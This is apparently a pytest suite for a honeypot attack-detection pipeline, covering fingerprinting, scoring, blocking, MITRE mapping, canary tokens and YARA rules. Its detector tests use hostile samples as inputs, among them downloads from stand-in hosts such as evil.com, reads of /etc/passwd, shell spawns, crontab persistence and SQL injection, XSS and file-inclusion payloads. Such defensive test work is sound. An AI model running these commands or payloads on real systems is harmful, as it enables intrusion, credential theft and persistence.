"""Comprehensive tests for all pipeline components (27 modules)."""

import pytest
import re
from datetime import timedelta


# ─── Logger ───────────────────────────────────────────────


class TestLogger:
    def test_validate_event(self):
        from pipeline.logger import validate_event

        assert validate_event(
            {
                "timestamp": "now",
                "honeypot": "ssh",
                "event_type": "login",
                "src_ip": "1.2.3.4",
            }
        )
        assert not validate_event({"timestamp": "now"})
        assert not validate_event({})

    def test_validate_event_missing_fields(self):
        from pipeline.logger import validate_event

        assert not validate_event({"honeypot": "ssh"})
        assert not validate_event({"src_ip": "1.2.3.4"})


# ─── Correlator ───────────────────────────────────────────


class TestCorrelator:
    def test_severity_scoring(self):
        from pipeline.correlator import AttackerCorrelator

        c = AttackerCorrelator()
        campaign = {
            "honeypots_touched": ["ssh", "http", "ftp"],
            "event_count": 50,
            "techniques_used": ["login_attempt", "sql_injection"],
        }
        score = c._calculate_severity(campaign)
        assert score > 0
        assert score <= 100

    def test_severity_labels(self):
        from pipeline.correlator import AttackerCorrelator

        c = AttackerCorrelator()
        assert c._score_to_severity(80) == "critical"
        assert c._score_to_severity(60) == "high"
        assert c._score_to_severity(30) == "medium"
        assert c._score_to_severity(15) == "low"
        assert c._score_to_severity(5) == "info"

    def test_severity_bounds(self):
        from pipeline.correlator import AttackerCorrelator

        c = AttackerCorrelator()
        assert c._score_to_severity(-1) == "info"
        assert c._score_to_severity(0) == "info"
        assert c._score_to_severity(101) == "critical"

    def test_severity_empty_campaign(self):
        from pipeline.correlator import AttackerCorrelator

        c = AttackerCorrelator()
        score = c._calculate_severity(
            {"honeypots_touched": [], "event_count": 0, "techniques_used": []}
        )
        assert score == 0


# ─── Enricher ─────────────────────────────────────────────


class TestEnricher:
    def test_attack_type_to_severity(self):
        from pipeline.enricher import _attack_type_to_severity

        assert _attack_type_to_severity("sql_injection") == "high"
        assert _attack_type_to_severity("port_scan") == "low"
        assert _attack_type_to_severity("ransomware_probe") == "critical"
        assert _attack_type_to_severity("normal_traffic") == "info"
        assert _attack_type_to_severity("unknown") == "info"
        assert _attack_type_to_severity("") == "info"

    def test_geoip_private_ip(self):
        from pipeline.enricher import GeoIPResolver

        resolver = GeoIPResolver()
        assert resolver._is_private_ip("10.0.0.1") is True
        assert resolver._is_private_ip("172.16.0.1") is True
        assert resolver._is_private_ip("192.168.1.1") is True
        assert resolver._is_private_ip("127.0.0.1") is True
        assert resolver._is_private_ip("8.8.8.8") is False
        assert resolver._is_private_ip("1.1.1.1") is False

    def test_geoip_invalid_ip(self):
        from pipeline.enricher import GeoIPResolver

        resolver = GeoIPResolver()
        assert resolver._is_private_ip("not-an-ip") is True


# ─── Scorer ───────────────────────────────────────────────


class TestScorer:
    def test_severity_weights(self):
        from pipeline.scorer import SEVERITY_WEIGHTS

        assert SEVERITY_WEIGHTS["info"] == 1
        assert SEVERITY_WEIGHTS["critical"] == 100
        assert SEVERITY_WEIGHTS["high"] == 40

    def test_decay_formula(self):
        from pipeline.scorer import DECAY_PER_DAY, MAX_SCORE

        assert DECAY_PER_DAY == 0.95
        assert MAX_SCORE == 100
        # After 1 day at decay 0.95
        assert abs(0.95 - (DECAY_PER_DAY**1)) < 0.001
        # After 7 days
        assert abs(0.95**7 - (DECAY_PER_DAY**7)) < 0.001

    def test_score_calculation_pattern(self):
        from pipeline.scorer import SEVERITY_WEIGHTS

        base = SEVERITY_WEIGHTS["high"]
        assert base == 40
        anomaly_mult = int(base * (1 + 0.5))
        assert anomaly_mult == 60
        tor_mult = int(anomaly_mult * 1.5)
        assert tor_mult == 90


# ─── Blocker ──────────────────────────────────────────────


class TestBlocker:
    def test_block_commands_default(self):
        from pipeline.blocker import BLOCK_COMMANDS

        cmd = BLOCK_COMMANDS["iptables"].format(ip="1.2.3.4")
        assert "iptables -A INPUT -s 1.2.3.4 -j DROP" in cmd

    def test_block_commands_ipv6(self):
        from pipeline.blocker import BLOCK_COMMANDS

        cmd = BLOCK_COMMANDS["ip6tables"].format(ip="::1")
        assert "ip6tables -A INPUT -s ::1 -j DROP" in cmd

    def test_unblock_commands(self):
        from pipeline.blocker import BLOCK_COMMANDS

        cmd = BLOCK_COMMANDS["unblock_iptables"].format(ip="5.6.7.8")
        assert "iptables -D INPUT -s 5.6.7.8 -j DROP" in cmd


# ─── Attack Fingerprinter ─────────────────────────────────


class TestFingerprinter:
    def test_http_tool_ua_regex(self):
        from pipeline.attack_fingerprinter import HTTP_TOOL_UA

        assert HTTP_TOOL_UA["sqlmap"].search("sqlmap/1.8.2") is not None
        assert HTTP_TOOL_UA["nmap"].search("Nmap Scripting Engine") is not None
        assert HTTP_TOOL_UA["curl"].search("curl/8.0") is not None
        assert (
            HTTP_TOOL_UA["python_requests"].search("python-requests/2.31") is not None
        )
        assert (
            HTTP_TOOL_UA["metasploit"].search("Mozilla/5.0 (compatible; MSIE 10.0")
            is not None
        )
        assert HTTP_TOOL_UA["gobuster"].search("gobuster/3.6") is not None
        assert HTTP_TOOL_UA["nikto"].search("Nikto/2.5") is not None
        assert HTTP_TOOL_UA["wpscan"].search("WPScan v3.8") is not None
        assert HTTP_TOOL_UA["burpsuite"].search("BurpSuite/2024") is not None

    def test_http_tool_ua_no_match(self):
        from pipeline.attack_fingerprinter import HTTP_TOOL_UA

        skip = {"chrome", "firefox"}
        for name, pattern in HTTP_TOOL_UA.items():
            if name in skip:
                continue
            assert (
                pattern.search("Mozilla/5.0 (Windows NT 10.0; Chrome/120)") is None
            ), f"{name} matched Chrome"

    def test_http_attack_path_sqli(self):
        from pipeline.attack_fingerprinter import HTTP_SQLI_PATTERNS

        payloads = [
            "' OR '1'='1",
            "admin'--",
            "1 UNION SELECT 1,2,3",
            "1; DROP TABLE users--",
            "sleep(5)",
        ]
        for p in payloads:
            matches = any(pat.search(p) for pat in HTTP_SQLI_PATTERNS)
            assert matches, f"SQLi pattern missed: {p}"

    def test_http_sqli_with_xss(self):
        from pipeline.attack_fingerprinter import HTTP_SQLI_PATTERNS

        matches = any(
            pat.search("<script>alert(1)</script>") for pat in HTTP_SQLI_PATTERNS
        )
        assert not matches, "SQLi pattern should not match XSS payload"

    def test_http_xss_patterns(self):
        from pipeline.attack_fingerprinter import HTTP_XSS_PATTERNS

        payloads = [
            "<script>alert(1)</script>",
            "onerror=alert(1)",
            "javascript:alert(1)",
            "<img src=x onload=alert(1)>",
            "<svg onload=alert(1)>",
        ]
        for p in payloads:
            matches = any(pat.search(p) for pat in HTTP_XSS_PATTERNS)
            assert matches, f"XSS pattern missed: {p}"

    def test_http_lfi_patterns(self):
        from pipeline.attack_fingerprinter import HTTP_LFI_PATTERNS

        payloads = [
            "../../../etc/passwd",
            "..\\windows\\win.ini",
            "file:///etc/passwd",
            "php://filter/convert.base64-encode/resource=index.php",
        ]
        for p in payloads:
            matches = any(pat.search(p) for pat in HTTP_LFI_PATTERNS)
            assert matches, f"LFI pattern missed: {p}"

    def test_ssh_client_signatures(self):
        from pipeline.attack_fingerprinter import SSH_CLIENT_SIGNATURES

        clients = {
            "SSH-2.0-libssh_0.9.6": ("libssh", "port_scan"),
            "SSH-2.0-PuTTY_Release_0.80": ("putty", "normal_traffic"),
            "SSH-2.0-OpenSSH_7.9": ("openssh_legacy", "brute_force"),
            "SSH-2.0-OpenSSH_9.2": ("openssh", "normal_traffic"),
            "dropbear_2022.83": ("dropbear", "iot_scan"),
            "SSH-2.0-cowrie": ("cowrie", "honeypot_detection"),
        }
        for banner, (expected_tool, expected_type) in clients.items():
            for pattern, tool, attack_type in SSH_CLIENT_SIGNATURES:
                if pattern.search(banner):
                    assert (
                        tool == expected_tool
                    ), f"Expected {expected_tool}, got {tool} for {banner}"
                    assert (
                        attack_type == expected_type
                    ), f"Expected {expected_type}, got {attack_type} for {banner}"
                    break
            else:
                pytest.fail(f"No signature matched for: {banner}")

    def test_ssh_command_patterns(self):
        from pipeline.attack_fingerprinter import SSH_COMMAND_PATTERNS

        commands = {
            "wget http://evil.com/payload.sh": ("wget_download", "payload_delivery"),
            "cat /etc/passwd": ("credential_theft", "credential_stuffing"),
            "python -c 'import pty; pty.spawn(\"/bin/sh\")'": (
                "code_execution",
                "ransomware_probe",
            ),
            "chmod +x payload.sh": ("permission_escalation", "ransomware_probe"),
            "nmap -sV 10.0.0.1": ("network_scanner", "port_scan"),
            "whoami": ("recon", "vulnerability_scan"),
            "ps aux": ("process_enum", "vulnerability_scan"),
            "netstat -tuln": ("network_enum", "vulnerability_scan"),
            "crontab -l": ("persistence", "ransomware_probe"),
        }
        for cmd, (expected_tool, expected_type) in commands.items():
            for pattern, tool, attack_type in SSH_COMMAND_PATTERNS:
                if pattern.search(cmd):
                    assert (
                        tool == expected_tool
                    ), f"Expected {expected_tool}, got {tool} for {cmd}"
                    assert (
                        attack_type == expected_type
                    ), f"Expected {expected_type}, got {attack_type} for {cmd}"
                    break
            else:
                pytest.fail(f"No pattern matched for command: {cmd}")

    def test_mysql_scan_queries(self):
        from pipeline.attack_fingerprinter import MYSQL_SCAN_QUERIES

        queries = {
            "SELECT * FROM information_schema.tables": ("sqlmap", "sql_injection"),
            "SELECT LOAD_FILE('/etc/passwd')": ("sqlmap", "data_exfiltration"),
            "SELECT SLEEP(5)": ("sqlmap", "sql_injection"),
            "1 UNION SELECT 1,2,3 FROM users": ("sqlmap", "sql_injection"),
            "SELECT @@version": ("sqlmap", "vulnerability_scan"),
            "GRANT ALL ON *.* TO 'admin'": ("metasploit", "privilege_escalation"),
        }
        for query, (expected_tool, expected_type) in queries.items():
            for pattern, tool, attack_type in MYSQL_SCAN_QUERIES:
                if pattern.search(query):
                    assert (
                        tool == expected_tool
                    ), f"Expected {expected_tool}, got {tool} for {query}"
                    assert (
                        attack_type == expected_type
                    ), f"Expected {expected_type}, got {attack_type} for {query}"
                    break
            else:
                pytest.fail(f"No pattern matched for query: {query}")


# ─── Canary ───────────────────────────────────────────────


class TestCanary:
    def test_generate_token(self):
        from pipeline.canary import generate_token, TOKEN_PREFIXES

        token = generate_token("aws_key")
        assert token.startswith(TOKEN_PREFIXES["aws_key"])
        assert len(token) > 20

    def test_generate_all_token_types(self):
        from pipeline.canary import generate_token, TOKEN_PREFIXES

        for token_type in TOKEN_PREFIXES:
            token = generate_token(token_type)
            assert token.startswith(TOKEN_PREFIXES[token_type])
            assert len(token) > 10

    def test_canary_manager(self):
        from pipeline.canary import CanaryManager

        mgr = CanaryManager()
        tokens = mgr.initialize_tokens()
        assert len(tokens) > 0

        first_token = tokens[0]["token"]
        result = mgr.check_token(first_token)
        assert result is not None

        alert = mgr.trigger_token(first_token, "5.6.7.8")
        assert alert["is_canary_trigger"]
        assert alert["severity"] == "critical"

    def test_canary_invalid_token(self):
        from pipeline.canary import CanaryManager

        mgr = CanaryManager()
        result = mgr.check_token("nonexistent-token")
        assert result is None


# ─── MITRE Mapper ─────────────────────────────────────────


class TestMITRE:
    def test_event_mapping(self):
        from pipeline.mitre_mapper import map_event_to_mitre

        result = map_event_to_mitre("sql_injection", "http")
        assert result["mitre_technique_id"] == "T1190"
        assert result["mitre_tactic"] == "Initial Access"

        result = map_event_to_mitre("unknown_event")
        assert result["mitre_technique_id"] == ""

    def test_matrix(self):
        from pipeline.mitre_mapper import get_mitre_matrix

        matrix = get_mitre_matrix()
        assert len(matrix) > 0
        assert "Initial Access" in matrix
        assert "Credential Access" in matrix
        assert "Execution" in matrix
        assert "Persistence" in matrix

    def test_known_mappings(self):
        from pipeline.mitre_mapper import map_event_to_mitre

        tests = {
            "brute_force": ("T1110", "Credential Access"),
            "port_scan": ("T1046", "Discovery"),
            "ransomware_probe": ("T1486", "Impact"),
            "ssh_brute_force": ("T1110.001", "Credential Access"),
        }
        for event_type, (technique, tactic) in tests.items():
            result = map_event_to_mitre(event_type)
            assert (
                result["mitre_technique_id"] == technique
            ), f"{event_type}: expected {technique}, got {result['mitre_technique_id']}"
            assert (
                result["mitre_tactic"] == tactic
            ), f"{event_type}: expected {tactic}, got {result['mitre_tactic']}"


# ─── Alerting ─────────────────────────────────────────────


class TestAlerting:
    def test_dedup_key(self):
        from pipeline.alerting import AlertDispatcher

        d = AlertDispatcher()
        key = d._dedup_key(
            {"src_ip": "1.2.3.4", "event_type": "brute_force", "data": {}}
        )
        assert "1.2.3.4" in key

        key2 = d._dedup_key(
            {
                "src_ip": "1.2.3.4",
                "event_type": "sql_injection",
                "data": {"event_type": "sql_attempt"},
            }
        )
        assert "sql_attempt" in key2


# ─── Forecast ─────────────────────────────────────────────


class TestForecast:
    def test_arima_forecast_shape(self):
        from pipeline.forecast import AttackForecaster

        f = AttackForecaster()
        values = [
            10,
            12,
            15,
            13,
            18,
            20,
            22,
            25,
            24,
            28,
            30,
            35,
            33,
            38,
            40,
            42,
            45,
            44,
            48,
            50,
            52,
            55,
            53,
            58,
        ]
        predicted, lower, upper = f._arima_forecast(values, steps=6)
        assert len(predicted) == 6
        assert len(lower) == 6
        assert len(upper) == 6

    def test_arima_forecast_increasing(self):
        from pipeline.forecast import AttackForecaster

        f = AttackForecaster()
        values = [10 + i for i in range(48)]
        predicted, lower, upper = f._arima_forecast(values, steps=3)
        for i in range(3):
            assert predicted[i] >= lower[i]
            assert predicted[i] <= upper[i]

    def test_arima_forecast_small_data(self):
        from pipeline.forecast import AttackForecaster

        f = AttackForecaster()
        values = [1, 2, 3]
        predicted, lower, upper = f._arima_forecast(values, steps=2)
        assert len(predicted) == 2

    def test_arima_forecast_empty(self):
        from pipeline.forecast import AttackForecaster

        f = AttackForecaster()
        predicted, lower, upper = f._arima_forecast([], steps=3)
        assert len(predicted) == 3
        assert all(p == 0 for p in predicted)


# ─── Honeypot Detector ────────────────────────────────────


class TestHoneypotDetector:
    def test_vm_indicators_regex(self):
        from pipeline.honeypot_detector import VM_INDICATORS

        for indicator_name, regex_str, confidence in VM_INDICATORS:
            if hasattr(re, "escape"):
                pass
        # Just verify the list is non-empty and well-formed
        assert len(VM_INDICATORS) >= 10
        for name, pattern, conf in VM_INDICATORS:
            assert 0 < conf <= 1.0
            assert isinstance(name, str)
            assert isinstance(pattern, str)

    def test_sandbox_indicators(self):
        from pipeline.honeypot_detector import SANDBOX_INDICATORS

        assert len(SANDBOX_INDICATORS) >= 5
        for name, pattern, conf in SANDBOX_INDICATORS:
            assert 0 < conf <= 1.0

    def test_filesystem_probe_indicators(self):
        from pipeline.honeypot_detector import FILESYSTEM_PROBE_INDICATORS

        assert len(FILESYSTEM_PROBE_INDICATORS) >= 3
        for name, pattern, conf in FILESYSTEM_PROBE_INDICATORS:
            assert 0 < conf <= 1.0


# ─── Payload Scanner ──────────────────────────────────────


class TestPayloadScanner:
    def test_yara_rules_defined(self):
        from pipeline.payload_scanner import YARA_RULES

        assert "rule SuspiciousPowerShell" in YARA_RULES
        assert "rule Base64Payload" in YARA_RULES
        assert "rule WebShell" in YARA_RULES
        assert "rule MaliciousScript" in YARA_RULES

    def test_yara_rule_content(self):
        from pipeline.payload_scanner import YARA_RULES

        assert "-enc" in YARA_RULES
        assert "downloadstring" in YARA_RULES
        assert "<?php" in YARA_RULES
        assert "base64_decode" in YARA_RULES

    def test_payload_storage_path(self):
        from pipeline.payload_scanner import PAYLOAD_STORAGE

        assert PAYLOAD_STORAGE is not None
        assert isinstance(PAYLOAD_STORAGE, str)


# ─── Federation ───────────────────────────────────────────


class TestFederation:
    def test_gossip_interval_default(self):
        from pipeline.federation import GOSSIP_INTERVAL

        assert GOSSIP_INTERVAL >= 60

    def test_peer_api_key_default(self):
        from pipeline.federation import PEER_API_KEY

        assert isinstance(PEER_API_KEY, str)
        assert len(PEER_API_KEY) > 0


# ─── Replay Engine ────────────────────────────────────────


class TestReplayEngine:
    def test_detection_categories(self):
        from pipeline.replay_engine import DETECTION_CATEGORIES

        expected_categories = [
            "network_ioc",
            "file_access",
            "persistence",
            "recon",
            "lateral_movement",
            "code_execution",
            "tool_signature",
        ]
        for cat in expected_categories:
            assert cat in DETECTION_CATEGORIES, f"Missing category: {cat}"
            assert "patterns" in DETECTION_CATEGORIES[cat]
            assert "weight" in DETECTION_CATEGORIES[cat]
            assert len(DETECTION_CATEGORIES[cat]["patterns"]) > 0

    def test_detection_patterns_match(self):
        from pipeline.replay_engine import DETECTION_CATEGORIES

        test_cases = [
            ("network_ioc", "wget http://evil.com/payload.sh"),
            ("network_ioc", "curl -O http://malware.net/bot"),
            ("file_access", "cat /etc/passwd"),
            ("file_access", "chmod +x script.sh"),
            ("persistence", "crontab -e"),
            ("persistence", "echo '*/5 * * * * /bin/evil' | crontab"),
            ("recon", "whoami"),
            ("recon", "uname -a"),
            ("lateral_movement", "ssh root@10.0.0.2"),
            ("lateral_movement", "wmic /node:10.0.0.3 process call create cmd.exe"),
            ("code_execution", "python -c 'import os; os.system(\"id\")'"),
            ("code_execution", "bash -c 'echo test'"),
            ("tool_signature", "nmap -sV 10.0.0.1"),
            ("tool_signature", "sqlmap -u http://target.com --batch"),
        ]
        for category, command in test_cases:
            cat = DETECTION_CATEGORIES[category]
            matched = any(re.search(p, command) for p in cat["patterns"])
            assert matched, f"Category '{category}' pattern missed: {command}"

    def test_detection_weights_sum(self):
        from pipeline.replay_engine import DETECTION_CATEGORIES

        total_weight = sum(cat["weight"] for cat in DETECTION_CATEGORIES.values())
        assert abs(total_weight - 1.25) < 0.01  # Categories overlap, weight != 1


# ─── Campaign Clusterer ───────────────────────────────────


class TestCampaignClusterer:
    def test_campaign_name_templates(self):
        from pipeline.campaign_clusterer import (
            CAMPAIGN_NAME_TEMPLATES,
            ADJECTIVES,
            NOUNS,
        )

        assert len(CAMPAIGN_NAME_TEMPLATES) >= 5
        assert len(ADJECTIVES) >= 10
        assert len(NOUNS) >= 10

    def test_campaign_phases(self):
        from pipeline.campaign_clusterer import CAMPAIGN_PHASES

        assert "reconnaissance" in CAMPAIGN_PHASES
        assert "initial_access" in CAMPAIGN_PHASES
        assert "lateral_movement" in CAMPAIGN_PHASES
        assert "exfiltration" in CAMPAIGN_PHASES
        assert len(CAMPAIGN_PHASES) == 13

    def test_cluster_config(self):
        from pipeline.campaign_clusterer import (
            MIN_CLUSTER_SIZE,
            CLUSTER_EPS,
            CLUSTER_MIN_SAMPLES,
        )

        assert MIN_CLUSTER_SIZE >= 2
        assert 0 < CLUSTER_EPS <= 1
        assert CLUSTER_MIN_SAMPLES >= 2


# ─── Cross-Session Correlator ─────────────────────────────


class TestCrossSessionCorrelator:
    def test_imports(self):
        from pipeline.cross_session_correlator import CrossSessionCorrelator

        assert CrossSessionCorrelator is not None

    def test_config_constants(self):
        from pipeline.cross_session_correlator import (
            POLL_INTERVAL,
            SIMILARITY_THRESHOLD,
        )

        assert POLL_INTERVAL >= 10
        assert 0 < SIMILARITY_THRESHOLD <= 1


# ─── Threat Intel Feed ────────────────────────────────────


class TestThreatIntelFeed:
    def test_imports(self):
        from pipeline.threat_intel_feed import ThreatIntelFeed

        assert ThreatIntelFeed is not None

    def test_config_constants(self):
        from pipeline.threat_intel_feed import FEED_INTERVAL, FEED_LOOKBACK_HOURS

        assert FEED_INTERVAL >= 60
        assert FEED_LOOKBACK_HOURS >= 1


# ─── Intelligence Consumer ────────────────────────────────


class TestIntelConsumer:
    def test_imports(self):
        from pipeline.intelligence_consumer import IntelligenceConsumer

        assert IntelligenceConsumer is not None


# ─── Cross-IP Correlator ──────────────────────────────────


class TestCrossIPCorrelator:
    def test_imports(self):
        from pipeline.cross_ip_correlator import CrossIPCorrelator

        assert CrossIPCorrelator is not None


# ─── Session Cleanup ──────────────────────────────────────


class TestSessionCleanup:
    def test_constants(self):
        from pipeline.session_cleanup import (
            SESSION_STREAM_TTL,
            SESSION_DB_TTL,
            CLEANUP_INTERVAL,
        )

        assert SESSION_STREAM_TTL >= timedelta(hours=1)
        assert SESSION_DB_TTL >= timedelta(hours=1)
        assert CLEANUP_INTERVAL >= 60


# ─── Cowrie Bridge ────────────────────────────────────────


class TestCowrieBridge:
    def test_event_map(self):
        from pipeline.cowrie_bridge import COWRIE_EVENT_MAP

        assert "cowrie.login.success" in COWRIE_EVENT_MAP
        assert "cowrie.login.failed" in COWRIE_EVENT_MAP
        assert "cowrie.command.input" in COWRIE_EVENT_MAP
        assert "cowrie.session.file_download" in COWRIE_EVENT_MAP
        assert len(COWRIE_EVENT_MAP) >= 5


# ─── STIX Generator ───────────────────────────────────────


class TestSTIX:
    def test_stix_bundle(self):
        from pipeline.stix_gen import events_to_stix_bundle

        events = [
            {
                "src_ip": "1.2.3.4",
                "event_type": "brute_force",
                "honeypot": "ssh",
                "timestamp": "2024-01-01T00:00:00",
            },
            {
                "src_ip": "5.6.7.8",
                "event_type": "sql_injection",
                "honeypot": "http",
                "timestamp": "2024-01-01T00:00:00",
            },
        ]
        bundle = events_to_stix_bundle(events)
        assert bundle["type"] == "bundle"
        assert len(bundle["objects"]) >= 1

    def test_stix_bundle_empty(self):
        from pipeline.stix_gen import events_to_stix_bundle

        bundle = events_to_stix_bundle([])
        assert bundle["type"] == "bundle"
        assert len(bundle["objects"]) >= 1
